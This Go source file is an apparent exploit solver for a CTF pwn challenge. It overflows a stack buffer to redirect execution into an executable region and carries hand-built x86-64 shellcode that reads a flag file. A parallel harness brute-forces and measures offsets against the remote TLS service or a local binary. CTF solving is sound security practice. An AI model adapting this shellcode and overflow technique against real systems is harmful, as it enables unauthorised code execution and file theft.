// aeggert solves Nordpolens æggejagt (NC3CTF 2026, pwn, CTFd id 25).
//
// The service (socat TCP-LISTEN:1337,reuseaddr,fork EXEC:/home/ctf/aeggejagt)
// runs one process per connection:
//
//	region = mmap(NULL, 0x1000, PROT_READ|WRITE|EXEC, MAP_PRIVATE|ANONYMOUS, -1, 0)
//	for i := 0; i < 4096; i++ { region[i] = byte(7*i + 19) }
//	printf("Nisselandskabet starter her: %p\n", region)
//	getrandom(&r, 8, 0); slot = (r*0x8fae0ebb9902bc71 >> 32) >> 11 % 0xe41 + 0x100
//	read(0, region+slot, 192)      // the gift
//	julefred()                     // seccomp, 15 named syscalls, default ALLOW
//	collect_note()                 // puts(prompt); read(0, rbp-8, 0x48); close(0)
//
// The card is read into an 8-byte stack slot with a 72-byte length, so it
// overwrites the saved rbp and the return address. Region bytes depend only on
// offset mod 256, so an entry offset's instruction slide is fixed; only the
// distance to the gift changes. We return into a slide that walks forward into
// the gift, whose first bytes are a NOP sled ending in the shellcode.
//
// -slot pins the gift slot through bin/eggseed.so (a getrandom shim) so probing
// is deterministic. -cov measures, per slide phase, how many slot residues it
// reaches; that fraction is the online hit probability, since the slot is
// uniform and re-rolled per connection.
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	slotBase  = 0x100
	slotCount = 0xe41
	giftLen   = 192
	cardLen   = 24 // 8 payload + 8 saved rbp + 8 return address
)

// slotFor maps the service's 8 random bytes to its gift offset. The service
// divides by 0xe41 with a multiply-high magic and takes the remainder, which
// is exactly a modulo.
func slotFor(v uint64) int {
	return int(v%slotCount) + slotBase
}

// seedFor returns raw getrandom bytes that yield the wanted slot.
func seedFor(slot int) uint64 {
	return uint64(slot - slotBase)
}

// shellcode opens path, dumps it to stdout and exits. Position independent: a
// call/pop pair recovers the address of the inline path string.
func shellcode(path string) []byte {
	body := []byte{
		0x5f,                                  // pop rdi -> path, the return address the call left behind
		0x4c, 0x8d, 0x67, byte(len(path) + 1), // lea r12,[rdi+len+1]: read buffer past the NUL, clear of the sled
		0x31, 0xf6, // xor esi,esi (O_RDONLY flags)
		0x31, 0xc0, // xor eax, eax
		0x99,                         // cdq (rdx = 0, mode)
		0xb8, 0x02, 0x00, 0x00, 0x00, // mov eax, 2 (SYS_open)
		0x0f, 0x05, // syscall -> fd 0, collect_note closed stdin
		0x48, 0x89, 0xc7, // mov rdi, rax
		0x4c, 0x89, 0xe6, // mov rsi, r12
		0xba, 0x78, 0x00, 0x00, 0x00, // mov edx, 120
		0x31, 0xc0, // xor eax, eax (SYS_read)
		0x0f, 0x05, // syscall
		0x48, 0x89, 0xc2, // mov rdx, rax (n)
		0xbf, 0x01, 0x00, 0x00, 0x00, // mov edi, 1
		0xb8, 0x01, 0x00, 0x00, 0x00, // mov eax, 1 (SYS_write)
		0x0f, 0x05, // syscall
		0xb8, 0x3c, 0x00, 0x00, 0x00, // mov eax, 60 (SYS_exit)
		0xbf, 0x07, 0x00, 0x00, 0x00, // mov edi, 7: exit status marks a landed slide
		0x0f, 0x05, // syscall
	}
	out := []byte{0xeb, byte(len(body))} // jmp short _get, relative to the next instruction
	out = append(out, body...)
	rel := -(5 + len(body)) // call _start, landing on the pop rsi above
	out = append(out, 0xe8, byte(rel), byte(rel>>8), byte(rel>>16), byte(rel>>24))
	out = append(out, path...)
	out = append(out, 0)
	return out
}

// gift returns 192 bytes: NOP sled first, shellcode at the tail, so a slide
// entering anywhere in the sled runs into the shellcode.
func gift(path string) []byte {
	sc := shellcode(path)
	g := make([]byte, giftLen)
	for i := range g {
		g[i] = 0x90
	}
	copy(g[giftLen-len(sc):], sc)
	return g
}

type conn interface {
	io.ReadWriteCloser
	status() int
}

type tcpConn struct{ c net.Conn }

func (t tcpConn) Read(p []byte) (int, error)  { return t.c.Read(p) }
func (t tcpConn) Write(p []byte) (int, error) { return t.c.Write(p) }
func (t tcpConn) Close() error                { return t.c.Close() }
func (t tcpConn) status() int                 { return 0 }

// dialOpenSSL talks to the service through openssl s_client, which is the
// handshake the instance's TLS front answers with the line protocol; Go's
// crypto/tls session resumption left the connection silent.
func dialOpenSSL(host string) (conn, error) {
	cmd := exec.Command("openssl", "s_client", "-quiet", "-connect", host)
	in, err := cmd.StdinPipe()
	if err != nil {
		return nil, err
	}
	out, err := cmd.StdoutPipe()
	if err != nil {
		return nil, err
	}
	cmd.Stderr = nil
	if err := cmd.Start(); err != nil {
		return nil, err
	}
	return &localConn{r: bufio.NewReader(out), w: in, cmd: cmd}, nil
}

func dialTCP(host string) (conn, error) {
	c, err := net.DialTimeout("tcp", host, 15*time.Second)
	if err != nil {
		return nil, err
	}
	tc := tls.Client(c, &tls.Config{InsecureSkipVerify: true})
	if err := tc.Handshake(); err != nil {
		c.Close()
		return nil, err
	}
	return tcpConn{c: tc}, nil
}

type localConn struct {
	r      *bufio.Reader
	w      io.WriteCloser
	cmd    *exec.Cmd
	closed bool
	st     int
}

func dialLocal(bin, preload, seed string) (conn, error) {
	cmd := exec.Command(bin)
	if preload != "" {
		// The loader resolves LD_PRELOAD against the child's cwd, so an absolute
		// path is required or the getrandom shim is silently skipped.
		abs, err := filepath.Abs(preload)
		if err != nil {
			return nil, err
		}
		cmd.Env = append(os.Environ(), "LD_PRELOAD="+abs, "EGGSEED="+seed)
	}
	in, err := cmd.StdinPipe()
	if err != nil {
		return nil, err
	}
	out, err := cmd.StdoutPipe()
	if err != nil {
		return nil, err
	}
	if err := cmd.Start(); err != nil {
		return nil, err
	}
	return &localConn{r: bufio.NewReader(out), w: in, cmd: cmd}, nil
}

func (l *localConn) Read(p []byte) (int, error)  { return l.r.Read(p) }
func (l *localConn) Write(p []byte) (int, error) { return l.w.Write(p) }
func (l *localConn) Close() error {
	if l.closed {
		return nil
	}
	l.closed = true
	l.w.Close()
	err := l.cmd.Wait()
	if ws, ok := l.cmd.ProcessState.Sys().(syscall.WaitStatus); ok {
		if ws.Signaled() {
			l.st = int(ws.Signal())
		} else {
			l.st = 256 + ws.ExitStatus()
		}
	}
	return err
}
func (l *localConn) status() int { return l.st }

var (
	baseRe = regexp.MustCompile(`Nisselandskabet starter her: (0x[0-9a-f]+)`)
	flagRe = regexp.MustCompile(`NC3\{[^}\n]*\}`)
)

// readUntil drains the stream until marker appears, returning everything read.
// Each prompt is consumed before the next line is sent, so the gift read and
// the card read each receive exactly their own bytes.
func readUntil(rd *bufio.Reader, marker string) (string, error) {
	var acc []byte
	buf := make([]byte, 4096)
	for !strings.Contains(string(acc), marker) {
		n, err := rd.Read(buf)
		acc = append(acc, buf[:n]...)
		if err != nil {
			return string(acc), err
		}
	}
	return string(acc), nil
}

// attempt opens one connection, sends a gift and a card that returns into
// region+off. It reports the flag, the reply and the exit status (0 = clean).
func attempt(off int, g []byte, seed string, newConn func(string) (conn, error)) (bool, string, int, error) {
	c, err := newConn(seed)
	if err != nil {
		return false, "", 0, err
	}
	defer c.Close()
	rd := bufio.NewReader(c)
	head, err := readUntil(rd, "Giv din gave")
	if err != nil {
		return false, head, 0, err
	}
	m := baseRe.FindStringSubmatch(head)
	if m == nil {
		return false, head, 0, fmt.Errorf("no base address in %q", head)
	}
	var base uint64
	if _, err := fmt.Sscanf(m[1], "0x%x", &base); err != nil {
		return false, head, 0, err
	}
	if _, err := c.Write(g); err != nil {
		return false, head, 0, err
	}
	if _, err := readUntil(rd, "Skriv en lille hilsen"); err != nil {
		return false, head, 0, err
	}
	card := make([]byte, cardLen)
	copy(card, "AAAAAAAA")
	ret := base + uint64(off)
	for i := 0; i < 8; i++ {
		card[16+i] = byte(ret >> (8 * i))
	}
	if _, err := c.Write(card); err != nil {
		return false, head, 0, err
	}
	rest, _ := io.ReadAll(rd)
	reply := head + string(rest)
	// Reap the child before asking for its status.
	c.Close()
	return strings.Contains(reply, "NC3{"), reply, c.status(), nil
}

type tally struct {
	runs, hits, clean int
}

func main() {
	host := flag.String("host", "", "host:port (TLS)")
	local := flag.String("local", "", "aeggejagt binary to test against")
	preload := flag.String("preload", "bin/eggseed.so", "getrandom shim that pins the slot")
	path := flag.String("path", "/opt/julemanden/hemmelige-gaver/nordpol/flag.txt", "file the shellcode reads")
	entry := flag.Int("entry", -1, "region offset to return into")
	slot := flag.Int("slot", -1, "pin the gift slot (offline probing)")
	tries := flag.Int("tries", 20, "connections per entry offset")
	probe := flag.Bool("probe", false, "measure hits per entry offset at a pinned slot")
	covmap := flag.Bool("covmap", false, "against the real binary: per entry, which pinned slots land the slide")
	estride := flag.Int("estride", 0x40, "covmap: step over entry offsets")
	cov := flag.Bool("cov", false, "measure per slide phase how many slot residues it reaches")
	stride := flag.Int("stride", 1, "probe/cov: step over offsets or residues")
	from := flag.Int("from", slotBase, "probe: first entry offset")
	to := flag.Int("to", slotBase+slotCount, "probe: last entry offset (exclusive)")
	parallel := flag.Int("parallel", 40, "concurrent attempts")
	useOpenSSL := flag.Bool("openssl", false, "reach the instance through openssl s_client")
	verbose := flag.Bool("v", false, "print transcripts")
	dump := flag.String("dump", "", "write the 192 gift bytes here and exit")
	flag.Parse()
	if *dump != "" {
		if err := os.WriteFile(*dump, gift(*path), 0o644); err != nil {
			fmt.Fprintln(os.Stderr, err)
			os.Exit(1)
		}
		fmt.Printf("wrote 192 gift bytes for path %s\n", *path)
		return
	}

	sc := shellcode(*path)
	if len(sc) > giftLen {
		fmt.Fprintf(os.Stderr, "shellcode does not fit in the gift: %d bytes\n", len(sc))
		return
	}
	g := gift(*path)

	pinned := *local != "" && *preload != "" && (*slot >= 0 || *covmap)
	seed := ""
	if pinned {
		seed = fmt.Sprintf("0x%x", seedFor(*slot))
	} else if *local != "" {
		// Without a pinned slot let the child use the real getrandom: the shim
		// would otherwise return EGGSEED (zero) on every connection.
		*preload = ""
	}
	newConn := func(s string) (conn, error) {
		if *local != "" {
			return dialLocal(*local, *preload, s)
		}
		if *host != "" {
			if *useOpenSSL {
				return dialOpenSSL(*host)
			}
			return dialTCP(*host)
		}
		return nil, fmt.Errorf("give -host or -local")
	}
	run := func(off int, s string) (bool, int, error) {
		ok, _, st, err := attempt(off, g, s, newConn)
		return ok, st, err
	}

	if *covmap {
		sem := make(chan struct{}, *parallel)
		for e := *from; e < *to; e += *estride {
			var mu sync.Mutex
			var hits []int
			var wg sync.WaitGroup
			for s := slotBase; s < slotBase+slotCount; s++ {
				wg.Add(1)
				sem <- struct{}{}
				go func(off, slot int) {
					defer wg.Done()
					defer func() { <-sem }()
					ok, _, st, err := attempt(off, g, fmt.Sprintf("0x%x", seedFor(slot)), newConn)
					if err != nil {
						return
					}
					if ok || st == 256+7 {
						mu.Lock()
						hits = append(hits, slot)
						mu.Unlock()
					}
				}(e, s)
			}
			wg.Wait()
			sort.Ints(hits)
			span := ""
			if len(hits) > 0 {
				run, best := []int{hits[0]}, [3]int{hits[0], hits[0], 1}
				for _, x := range hits[1:] {
					if x == run[len(run)-1]+1 {
						run = append(run, x)
					} else {
						if len(run) > best[2] {
							best = [3]int{run[0], run[len(run)-1], len(run)}
						}
						run = []int{x}
					}
				}
				if len(run) > best[2] {
					best = [3]int{run[0], run[len(run)-1], len(run)}
				}
				span = fmt.Sprintf(", longest 0x%x..0x%x (%d)", best[0], best[1], best[2])
			}
			fmt.Printf("COVMAP entry 0x%x hits %d slots%s\n", e, len(hits), span)
		}
		return
	}

	if *cov {
		var mu sync.Mutex
		res := map[int]*tally{}
		sem := make(chan struct{}, *parallel)
		var wg sync.WaitGroup
		for p := 0; p < 256; p++ {
			for r := 0; r < 256; r += *stride {
				wg.Add(1)
				sem <- struct{}{}
				go func(p, r int) {
					defer wg.Done()
					defer func() { <-sem }()
					want := slotBase + ((r - slotBase + 256) & 0xff)
					// Only slots at or after the entry are reachable by a
					// forward slide, so count those alone.
					if want >= slotBase+slotCount || want < slotBase+p {
						return
					}
					ok, _, err := run(slotBase+p, fmt.Sprintf("0x%x", seedFor(want)))
					if err != nil {
						fmt.Fprintf(os.Stderr, "phase 0x%x slot 0x%x: %v\n", p, want, err)
						return
					}
					mu.Lock()
					t := res[p]
					if t == nil {
						t = &tally{}
						res[p] = t
					}
					t.runs++
					if ok {
						t.hits++
					}
					mu.Unlock()
				}(p, r)
			}
		}
		wg.Wait()
		var phases []int
		for p := range res {
			phases = append(phases, p)
		}
		sort.Slice(phases, func(i, j int) bool { return res[phases[i]].hits > res[phases[j]].hits })
		n := 15
		if len(phases) < n {
			n = len(phases)
		}
		for _, p := range phases[:n] {
			t := res[p]
			fmt.Printf("phase 0x%02x entry 0x%03x reaches %d/%d residues\n", p, slotBase+p, t.hits, t.runs)
		}
		if n > 0 {
			t := res[phases[0]]
			fmt.Printf("BEST phase 0x%02x entry 0x%03x %d/%d\n", phases[0], slotBase+phases[0], t.hits, t.runs)
		}
		return
	}

	if *probe {
		var mu sync.Mutex
		res := map[int]*tally{}
		sem := make(chan struct{}, *parallel)
		var wg sync.WaitGroup
		for off := *from; off < *to; off += *stride {
			for r := 0; r < *tries; r++ {
				wg.Add(1)
				sem <- struct{}{}
				go func(off int) {
					defer wg.Done()
					defer func() { <-sem }()
					ok, st, err := run(off, seed)
					if err != nil {
						fmt.Fprintf(os.Stderr, "entry 0x%x: %v\n", off, err)
						return
					}
					mu.Lock()
					t := res[off]
					if t == nil {
						t = &tally{}
						res[off] = t
					}
					t.runs++
					if ok {
						t.hits++
					}
					if st == 0 {
						t.clean++
					}
					mu.Unlock()
				}(off)
			}
		}
		wg.Wait()
		var offs []int
		for o := range res {
			offs = append(offs, o)
		}
		sort.Slice(offs, func(i, j int) bool {
			a, b := res[offs[i]], res[offs[j]]
			if a.hits != b.hits {
				return a.hits > b.hits
			}
			return a.clean > b.clean
		})
		n := 20
		if len(offs) < n {
			n = len(offs)
		}
		for _, o := range offs[:n] {
			t := res[o]
			fmt.Printf("entry 0x%03x hits %d/%d clean %d/%d\n", o, t.hits, t.runs, t.clean, t.runs)
		}
		if n == 0 {
			fmt.Println("no entries measured")
			return
		}
		t := res[offs[0]]
		fmt.Printf("BEST 0x%03x hits=%d/%d clean=%d/%d\n", offs[0], t.hits, t.runs, t.clean, t.runs)
		return
	}

	off := *entry
	if off < 0 {
		off = slotBase
	}
	if pinned {
		fmt.Printf("pinned slot 0x%x via seed %s, entry 0x%x\n", *slot, seed, off)
	}
	for t := 0; t < *tries; t++ {
		ok, reply, st, err := attempt(off, g, seed, newConn)
		if err != nil {
			fmt.Printf("try %d: %v\n", t+1, err)
			continue
		}
		if ok {
			fmt.Printf("FLAG %s (entry 0x%x, try %d, status %d)\n", flagRe.FindString(reply), off, t+1, st)
			return
		}
		if *verbose {
			fmt.Printf("try %d missed at entry 0x%x, status %d: %s\n", t+1, off, st, strings.TrimSpace(reply))
		}
	}
	fmt.Printf("no flag after %d tries at entry 0x%x\n", *tries, off)
}
